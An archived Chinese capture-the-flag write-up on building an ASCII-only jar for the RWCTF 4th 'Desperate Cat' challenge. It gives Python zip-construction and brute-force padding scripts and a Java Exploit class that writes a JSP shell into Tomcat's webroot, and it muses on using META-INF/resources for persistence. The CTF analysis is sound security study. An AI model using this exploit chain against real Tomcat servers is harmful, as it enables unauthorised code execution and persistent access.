---
title: RWCTF 4th Desperate Cat ASCII Jar Writeup
author: c0ny1
blog_name: 回忆飘如雪
blog_url: https://gv7.me/
source_url: https://gv7.me/articles/2022/rwctf-4th-desperate-cat-ascii-jar-writeup
published_at: '2022-02-13'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- ctf
summary: 0x00 背景出题人的Writeup当中提到了一个非预期解，上传一个ASCII jar并执行它来解题。思路都好理解，但如何构造这个特殊的jar，一笔带过了。文章里介绍的工具也是不能直接使用的。这篇文章主要是分享ASCII jar的构造思路。
  在开始之前，我们先思考一个问题，为何需要控制字节在ASCII(0-127)之内...
license: 版权归原作者所有
content_hash: sha256:f34be5685a27de7f0348789fd37a543af92245720224faee974db7a88d0b6f98
---

> **原文标题**：RWCTF 4th Desperate Cat ASCII Jar Writeup
> **作者 / 博客**：c0ny1（[回忆飘如雪](https://gv7.me/)）
> **原文链接**：<https://gv7.me/articles/2022/rwctf-4th-desperate-cat-ascii-jar-writeup>
> **发布日期**：2022-02-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 0x00 背景

出题人的[Writeup](https://mp.weixin.qq.com/s/QQ2xR32Fxj_nnMsFCucbCg)当中提到了一个非预期解，上传一个ASCII jar并执行它来解题。思路都好理解，但如何构造这个特殊的jar，一笔带过了。文章里介绍的工具也是不能直接使用的。这篇文章主要是分享ASCII jar的构造思路。

![ASCII ZIP Exploit](./images/01.webp)

**在开始之前，我们先思考一个问题，为何需要控制字节在ASCII(0-127)之内呢？**

这是因为题目写的文件内容是一个`String`而不是一个`byte[]`，`String`的编码决定着它的`byte[]`。各类编码是可以兼容ASCII的，无论怎么编码转换，ASCII范围的字符二进制都可以做到不变。

所以该题最终需要控制jar的内容在0-127同时不包含被转义的`&<'>"()`字符。

## 0x01 构造思路

jar格式包含着各类信息，我们需要让每一部分都在允许的字节范围内。但每部分生成的算法并不相同，所以需要分别构造，最终合并成一个合法的jar。

一个简单的jar格式大概如下

```python
def wrap_jar(raw_data,compressed_data,zip_entry_filename):
    crc = zlib.crc32(raw_data) % pow(2, 32)
    return (
        b'PK\3\4' +    # Magic
        binascii.unhexlify(
            '0a000000' +     # Version needed to extract
            '080000000000'   # Compression Method
        ) +
        struct.pack('<L', crc) +
        struct.pack('<L', len(compressed_data) % pow(2, 32)) +
        struct.pack('<L', len(raw_data) % pow(2, 32)) +
        struct.pack('<H', len(zip_entry_filename)) +
        b'\0\0' +
        zip_entry_filename +
        compressed_data +
        b'PK\1\2\0\0' +  # Magic
        binascii.unhexlify(
            '0a000000' +     # Version needed to extract
            '080000000000'
        ) +
        struct.pack('<L', crc) +
        struct.pack('<L', len(compressed_data) % pow(2, 32)) +
        struct.pack('<L', len(raw_data) % pow(2, 32)) +
        struct.pack('<L', len(zip_entry_filename)) +
        b'\0' * 10 +
        struct.pack('<L', 0) + # offset of file in archive
        zip_entry_filename +
        b'PK\5\6\0\0\0\0\0\0' + # Magic
        struct.pack('<H', 1) +  # number of files
        struct.pack('<L', len(zip_entry_filename) + 0x2e) + # size of CD
        struct.pack('<L', len(compressed_data) + len(zip_entry_filename) + 0x1e) + # offset of CD
        b'\0\0'
    )
```

要想让所有部分都在限定的ASCII范围，其实是需要如下7个部分要满足要求。

```python
1. compressed_data
2. struct.pack('<L', crc)
3. struct.pack('<L', len(raw_data) % pow(2, 32))
4. struct.pack('<L', len(compressed_data) % pow(2, 32))
5. struct.pack('<L', len(zip_entry_filename))
6. struct.pack('<L', len(zip_entry_filename) + 0x2e)
7. struct.pack('<L', len(compressed_data) + len(filename) + 0x1e)
```

这里`zip_entry_filename`为`Exploit.class`的话，5和6是满足要求的。1条件中的`compressed_data`是deflate算法压缩后的数据，这部分是可以调用`ascii-zip`项目中的实现来构造的。所以还剩下4部分需要限定下。

```python
1. struct.pack('<L', crc)
2. struct.pack('<L', len(raw_data) % pow(2, 32))
3. struct.pack('<L', len(compressed_data) % pow(2, 32))
4. struct.pack('<L', len(compressed_data) + len(zip_entry_filename) + 0x1e)
```

一个文件的`crc`，`raw_data`和`compressed_data`之间都是互相有影响的。当然可以尝试寻找一个数学公式能表达它们的关系，最终计算出符合条件的jar格式。这个显然是优雅的，但是实现成本比较高。我最终采用的是往class不断填充垃圾数据，直到4个部分都符合要求。

## 0x02 编写爆破脚本

假设我们构造的jar是往web目录下写一个jsp，代码可以如下，其中`paddingData`字段是填充垃圾数据的地方。

```java
import org.apache.jasper.compiler.StringInterpreter;
import org.apache.jasper.compiler.StringInterpreterFactory;
import java.io.FileOutputStream;

public class Exploit implements StringInterpreter {
    private static final String paddingData = "{PADDING_DATA}";

    // 要执行的代码
    public Exploit() throws Exception {
        String shell = "<%out.println(\\"Exploit by c0ny1@sglab\\");%>";
        FileOutputStream fos = new FileOutputStream("/opt/tomcat/webapps/ROOT/shell.jsp");
        fos.write(shell.getBytes());
        fos.close();
    }

    // 防止后续tomcat编译jsp报错
    @Override
    public String convertString(Class<?> c, String s, String attrName, Class<?> propEditorClass, boolean isNamedAttribute) {
        return new StringInterpreterFactory.DefaultStringInterpreter().convertString(c,s,attrName,propEditorClass,isNamedAttribute);
    }
}
```

使用上面作为模版代码，编写python脚本不断向paddingData字段填充垃圾数据，然后javac编译，最后计算class文件压缩之后是否符合条件。

```python
#!/usr/bin/env python
# autor: c0ny1
# date 2022-02-13
from __future__ import print_function

import time
import os
from compress import *

allow_bytes = []
disallowed_bytes = [38,60,39,62,34,40,41] # &<'>"()
for b in range(0,128): # ASCII
    if b in disallowed_bytes:
        continue
    allow_bytes.append(b)

if __name__ == '__main__':
    padding_char = 'A' # 填充的字符
    raw_filename = 'Exploit.class' # 原文件名
    zip_entity_filename = 'Exploit.class' # 压缩文件名
    jar_filename = 'ascii01.jar' # 保存文件名
    num = 1
    while True:
        # step1 动态生成java代码并编译
        javaCode = """
                java模版代码
                """
        padding_data = padding_char * num
        javaCode = javaCode.replace("{PADDING_DATA}", padding_data)

        f = open('Exploit.java', 'w')
        f.write(javaCode)
        f.close()
        time.sleep(0.1)

        os.system("javac -nowarn -g:none -source 1.5 -target 1.5 -cp jasper.jar Exploit.java")
        time.sleep(0.1)

        # step02 计算压缩之后的各个部分是否在允许的ASCII范围
        raw_data = bytearray(open(raw_filename, 'rb').read())
        compressor = ASCIICompressor(bytearray(allow_bytes))
        compressed_data = compressor.compress(raw_data)[0]
        crc = zlib.crc32(raw_data) % pow(2, 32)

        st_crc = struct.pack('<L', crc)
        st_raw_data = struct.pack('<L', len(raw_data) % pow(2, 32))
        st_compressed_data = struct.pack('<L', len(compressed_data) % pow(2, 32))
        st_cdzf = struct.pack('<L', len(compressed_data) + len(zip_entity_filename) + 0x1e)

        b_crc = isAllowBytes(st_crc, allow_bytes)
        b_raw_data = isAllowBytes(st_raw_data, allow_bytes)
        b_compressed_data = isAllowBytes(st_compressed_data, allow_bytes)
        b_cdzf = isAllowBytes(st_cdzf, allow_bytes)

        # step03 判断各个部分是否符在允许字节范围
        if b_crc and b_raw_data and b_compressed_data and b_cdzf:
            print('[+] CRC:{0} RDL:{1} CDL:{2} CDAFL:{3} Padding data: {4}*{5}'.format(b_crc, b_raw_data, b_compressed_data, b_cdzf, num, padding_char))
            # step04 保存最终ascii jar
            output = open(jar_filename, 'wb')
            output.write(wrap_jar(raw_data,compressed_data, zip_entity_filename.encode()))
            print('[+] Generate {0} success'.format(jar_filename))
            break
        else:
            print('[-] CRC:{0} RDL:{1} CDL:{2} CDAFL:{3} Padding data: {4}*{5}'.format(b_crc, b_raw_data,
                                                                                       b_compressed_data, b_cdzf, num,
                                                                                       padding_char))
        num = num + 1
```

我这边的编译环境是填充了`248个A`就满足要求了。

```bash
➜ ascii-jar git:(master) ✗ python3 ascii-jar-1.py
[-] CRC:False RDL:False CDL:True CDAFL:False Padding data: 1*A
[-] CRC:False RDL:False CDL:True CDAFL:False Padding data: 2*A
[-] CRC:False RDL:False CDL:True CDAFL:False Padding data: 3*A
......
[-] CRC:False RDL:True CDL:True CDAFL:True Padding data: 247*A
[+] CRC:True RDL:True CDL:True CDAFL:True Padding data: 248*A
[+] Generate ascii01.jar success
```

## 0x03 前后脏数据的处理

zip格式的文件都是支持前后加脏数据的，不过加脏数据之后需要修复下各类`offset`。可以使用zip命令进行修复,为了省事，这里我直接使用phith0n师傅的[PaddingZip](https://github.com/phith0n/PaddingZip)项目来修复。

```bash
$ python3 paddingzip.py -i ascii01.jar -o payload.jar -p "DIRTY DATA AT THE BEGINNING " -a "C0NY1 DIRTY DATA AT THE END"
file 'payload.jar' is generated
```

可能你会有疑问，为啥末尾的脏数据是`C0NY1` + `DIRTY DATA AT THE END`。这是因为题目的代码,在获取参数时进行了`trim`操作。

![trim方法的逻辑](./images/02.webp)

trim操作会将字符串首尾小于或等于`\u0020`的字符清理掉，而正常的zip文件末尾都是`00`等空字节结尾的，这会导致末尾数据丢失。

```java
// java.lang.String#trim
public String trim() {
    int len = value.length;
    int st = 0;
    char[] val = value;    /* avoid getfield opcode */

    while ((st < len) && (val[st] <= ' ')) {
        st++;
    }
    while ((st < len) && (val[len - 1] <= ' ')) {
        len--;
    }
    return ((st > 0) || (len < value.length)) ? substring(st, len) : this;
}
```

为了解决这个问题，我们需要一个大于`\u0020`的字符插入结尾，比如`C0NY1`。

修改offset之后，使用hex编辑器把`jar + C0NY1`的数据抠出来就是最终要提交的payload了。

![最终payload数据](./images/03.webp)

构造`META-INF/resources/shell.jsp`类型的`ascii-jar`更加简单，感兴趣的直接参考我github项目[ascii-jar](https://github.com/c0ny1/ascii-jar)当中`ascii-jar-2.py`的代码。

最后的利用步骤官方Writeup讲的很清楚，这里就不赘述了。

![最终利用](./images/04.webp)

## 0x04 总结

综合来看WreckTheLine战队的解法，我认为是最好的，两个步骤直接搞定。官方writeup写入非法jar，业务重启会崩溃。Sauercloud战队使用的`org.apache.jasper.compiler.StringInterpreter`并不能通杀tomcat。

最后感谢作者提供了这么好的一道ctf题，一道好题就像是一部不错的悬疑片，环环相扣耐人寻味。哪怕是解决之后脑海里依然在思考这些trick在实战中的意义，比如jar中的`META-INF/resources/`目录是不是可以用来做权限维持？

## 0x05 参考资料

- [RWCTF 4th Desperate Cat Writeup](https://mp.weixin.qq.com/s/QQ2xR32Fxj_nnMsFCucbCg)
- <https://users.cs.jmu.edu/buchhofp/forensics/formats/pkzip.html>
- <https://github.com/molnarg/ascii-zip>
- <https://github.com/Arusekk/ascii-zip>
- <https://github.com/phith0n/PaddingZip>
